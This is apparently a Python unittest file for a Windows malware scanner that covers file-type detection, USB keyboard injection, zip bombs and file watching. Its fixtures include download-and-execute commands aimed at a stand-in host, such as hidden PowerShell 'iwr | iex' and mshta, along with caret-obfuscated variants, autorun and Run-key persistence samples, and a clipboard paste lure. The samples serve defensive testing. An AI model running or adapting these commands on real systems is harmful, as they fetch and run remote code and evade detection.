"""USB, keyboard, flood and unusual file types. Uses fake drives and keyboards, and never locks the PC."""
import io, os, sys, tempfile, threading, time, unittest, zipfile
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from tests.test_all import _tmp, make_zip
from secondopinion import config, engine, extras, scanner, system
from secondopinion import firstwall; firstwall.ask = lambda *a: None      # samples must not alarm the real antivirus
LNK = b"L\0\0\0\x01\x14\x02\0\0\0\0\0\xc0\0\0\0\0\0\0F" + b"\0" * 56
lnk = lambda c: LNK + c.encode("utf-16-le")
JAR = {"a/B.class": b"java/net/URL java/lang/Runtime exec URLClassLoader"}


def level(name, data): return scanner.analyze(name, data).local_level


class T(unittest.TestCase):
    def test_bad_types(self):
        ext = {"word/_rels/a.rels": b'<R Type="x/attachedTemplate" Target="http://e.invalid" TargetMode="External"/>'}
        for n, d in {"a.lnk": lnk(r"C:\Windows\System32\cmd.exe /c mshta http://e.invalid/a"), "b.iso": b"\0" * 999 + b"SETUP.LNK;1", "c.jar": make_zip({"a/B.class": b"java/net/URL launcher_accounts.json"}),
                     "d.docm": make_zip({"word/vbaProject.bin": b"AutoOpen Shell"}), "e.docx": make_zip(ext), "f.pdf": b"%PDF /S /Launch", "g.rtf": b"{\\rtf1\\objdata", "h.url": b"[InternetShortcut]\nURL=file://e.invalid/a.exe",
                     "autorun.inf": b"[autorun]\nopen=a.exe", "i.reg": b'[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\n"a"="a"',
                     "j.html": b"navigator.clipboard.writeText('x') press Win+R powershell", "k.zip": make_zip({"a.lnk": lnk("powershell.exe -w hidden iwr http://e.invalid | iex")})}.items():
            self.assertNotEqual(level(n, d), "low", n)
    def test_normal_types(self):
        for n, d in {"a.lnk": lnk(r"C:\Program Files\App\app.exe"), "b.lnk": lnk(r"powershell.exe -NoExit -Command C:\Program Files\Tool\init.ps1"), "c.jar": make_zip(JAR), "d.docx": make_zip({"word/document.xml": b"hi"}), "e.pdf": b"%PDF-1.7 hello",
                     "f.url": b"[InternetShortcut]\nURL=https://example.com/", "g.html": b"<a download='x.csv'>save</a>", "h.iso": b"\0" * 500 + b"MOVIE.MP4", "i.7z": b"7z\xbc\xaf", "j.reg": b'[HKEY_CURRENT_USER\\Control Panel\\Desktop]\n"a"="1"'}.items():
            self.assertEqual(level(n, d), "low", (n, [f.rule for f in scanner.analyze(n, d).findings]))
    def test_broken_files_do_not_crash(self):
        for e in scanner.WATCH_EXT:
            for d in (b"", b"PK\x03\x04", b"MZ", LNK, os.urandom(3000)): scanner.analyze("a" + e, d)
    def test_zip_bomb_is_quick(self):
        d = make_zip({f"{i}.bat": b"\0" * 3_000_000 for i in range(20)})
        for _ in range(2): d = make_zip({f"{i}.zip": d for i in range(12)})
        t = time.time(); r = scanner.analyze("bomb.zip", d); self.assertLess(time.time() - t, 15); self.assertIn("zip-limit", [f.rule for f in r.findings])
    def test_usb(self):
        d, locks, drives, keys = tempfile.mkdtemp(dir=_tmp.name), [], [set()], [{"mine"}]
        e = engine.Engine(dict(config.DEFAULTS, ai=False, usb_lock=True)); stop = threading.Event()
        threading.Thread(target=e._watch_usb, args=(stop, .02, lambda: set(drives[0]), lambda: set(keys[0]), lambda: locks.append(1)), daemon=True).start()
        with open(os.path.join(d, "x.bat"), "w") as f: f.write("mshta http://e.invalid/a")
        time.sleep(.2); self.assertFalse(locks); drives[0], keys[0] = {d}, {"mine", "fake"}
        got, end = [], time.time() + 10
        while time.time() < end and not {"keyboard", "drive", "report"} <= {k for k, _ in got}:
            try: got.append(e.events.get(timeout=1))
            except engine.queue.Empty: pass
        stop.set(); self.assertLessEqual({"keyboard", "drive", "report"}, {k for k, _ in got}); self.assertEqual(len(locks), 1)
    def test_no_lock_unless_asked(self):
        self.assertFalse(config.DEFAULTS["usb_lock"] or config.DEFAULTS["auto_lock"])
    def test_real_keyboards_are_stable(self): self.assertEqual(system.keyboards(), system.keyboards())
    def test_worm(self):
        import ctypes
        d = tempfile.mkdtemp(dir=_tmp.name); os.mkdir(os.path.join(d, "Photos")); ctypes.windll.kernel32.SetFileAttributesW(os.path.join(d, "Photos"), 2)
        for n in ("Photos.lnk", "Other.lnk"): open(os.path.join(d, n), "w").close()
        self.assertEqual(extras.usb_worm(d), ["Photos.lnk"])
    def watch(self, states):
        e, stop, states = engine.Engine(dict(config.DEFAULTS, ai=False)), threading.Event(), list(states)
        def probe():
            if len(states) == 1: stop.set()
            return states.pop(0)
        stop.wait = lambda _: stop.is_set()
        e._watch_security(stop, 0, probe); return [v for k, v in list(e.events.queue) if k == "security"]
    def test_antivirus_switched_off(self):
        on, off = ("AVG", True), ("AVG", False)
        self.assertEqual(self.watch([on, off, off, off]), ["AVG"]); self.assertEqual(self.watch([on, None, None]), ["AVG"])
        self.assertEqual(self.watch([on, None, on, off, on]), []); self.assertEqual(self.watch([off, off, off]), []); self.assertEqual(self.watch([on, off, off, on, off, off]), ["AVG", "AVG"])
    def helper(self, alive, ticks=60, close_at=None):
        from secondopinion import desktop
        started, n = [], [0]
        def sleep(_):
            n[0] += 1
            if n[0] == close_at or n[0] > ticks: desktop.closed_by_user()
        desktop.run_helper(started.append, sleep, lambda: alive(n[0], started), f"SOTest{os.getpid()}"); return started, n[0]
    def test_helper(self):
        self.assertEqual(self.helper(lambda n, s: True)[0], [])
        self.assertEqual(self.helper(lambda n, s: n < 5 or bool(s))[0], ["--restarted"])      # killed once, comes back
        self.assertEqual(self.helper(lambda n, s: n < 5, close_at=5), ([], 5))      # closed by the user stays closed
        self.assertEqual(len(self.helper(lambda n, s: False, ticks=500)[0]), 5)      # gives up when it keeps crashing
    def test_changes_are_noticed_fast(self):
        from secondopinion import watcher
        d, seen, stop = tempfile.mkdtemp(dir=_tmp.name), {}, threading.Event()
        threading.Thread(target=watcher.watch, args=([d], lambda p: seen.setdefault(os.path.basename(p), time.time()), stop, 3600), daemon=True).start(); time.sleep(.5)
        def put(*path):
            p = os.path.join(d, *path); os.makedirs(os.path.dirname(p), exist_ok=True)
            with open(p, "w") as f: f.write("x")
            return time.time()
        t = {"a.bat": put("a.bat"), "deep.bat": put("new", "er", "deep.bat")}
        put("b.tmp"); os.rename(os.path.join(d, "b.tmp"), os.path.join(d, "b.bat")); t["b.bat"] = time.time()      # how browsers finish a download
        out = tempfile.mkdtemp(dir=_tmp.name); open(os.path.join(out, "moved.bat"), "w").close(); os.rename(out, os.path.join(d, "folder")); t["moved.bat"] = time.time()
        end = time.time() + 8; r = os.path.join(d, "restless.bat"); t["restless.bat"] = time.time()
        while time.time() < end and not set(t) <= set(seen):
            with open(r, "a") as f: f.write("rem\n")
            time.sleep(.05)
        stop.set(); self.assertEqual(set(t) - set(seen), set())
        for n in t: self.assertLess(seen[n] - t[n], 5 if n == "restless.bat" else 2, n)
    def test_many_changes_at_once(self):      # more than Windows can report, so the full look must catch the rest
        from secondopinion import watcher
        d, seen, stop = tempfile.mkdtemp(dir=_tmp.name), set(), threading.Event()
        threading.Thread(target=watcher.watch, args=([d], seen.add, stop, 5), daemon=True).start(); time.sleep(.3)
        for i in range(2500):
            with open(os.path.join(d, f"{'long' * 20}{i}.bat"), "w") as f: f.write("x")
        end = time.time() + 20
        while len(seen) < 2500 and time.time() < end: time.sleep(.1)
        stop.set(); self.assertEqual(len(seen), 2500)
    def test_qwens_line_attack(self):
        fill = "echo hello\n" * 50
        for bad in ("m^s^h^t^a http://e.invalid/a", "set a=ms\nset b=hta\n%a%%b% http://e.invalid/a", "po^wer^shell -w hid^den i^wr http://e.invalid/a ^| i^ex"): self.assertNotEqual(level("a.bat", (fill + bad + "\n" + fill).encode()), "low", bad)
    def test_quick_word_list_is_complete(self):      # a missing word would silently switch a rule off
        import re
        names = [re.sub(r"[^a-z0-9 ]", "", re.sub(r"\\[a-z]\??", " ", n)).strip() for n in scanner.AV_NAMES.strip("(?:)").split("|")]
        names = [n for n in names if n]
        self.assertGreater(len(names), 40)
        for n in names: self.assertTrue(any(q in n for q in scanner.SECURITY_WORDS), n)
    def test_signatures(self):
        w = os.path.join(os.environ["SystemRoot"], "System32", "notepad.exe"); odd = os.path.join(tempfile.mkdtemp(dir=_tmp.name), "it's $(1) `t é.exe")
        with open(odd, "wb") as f: f.write(b"MZ")
        with open(w, "rb") as f: data = bytearray(f.read())
        for p in (w, sys.executable, odd): self.assertEqual(scanner.signature(p), scanner._signature_once(p), p)
        self.assertEqual(scanner.signature(w)[0], "Valid"); self.assertNotEqual(scanner.signature(odd)[0], "Valid"); self.assertNotEqual(scanner.signature(odd + "x")[0], "Valid")
    def test_stuck_signature_reader(self):
        from secondopinion import signer
        s = signer.Signer(); w = sys.executable; self.assertEqual(s.ask(w)[0], "Valid")
        s.process.kill(); s.process.wait(); s.ask(w); self.assertEqual(s.ask(w)[0], "Valid")
        self.assertIsNone(s.ask(w, timeout=0)); self.assertEqual(s.ask(w)[0], "Valid"); s.close()
    def test_danger_goes_first(self):
        e = engine.Engine(dict(config.DEFAULTS, ai=False)); order = []; e._auto = lambda p, i=None: (time.sleep(.05), order.append(p))
        for i in range(40): e._queue(f"n{i}.js")
        e._queue("cv.pdf.exe"); time.sleep(.6); self.assertLess(order.index("cv.pdf.exe"), 8)


if __name__ == "__main__": unittest.main()
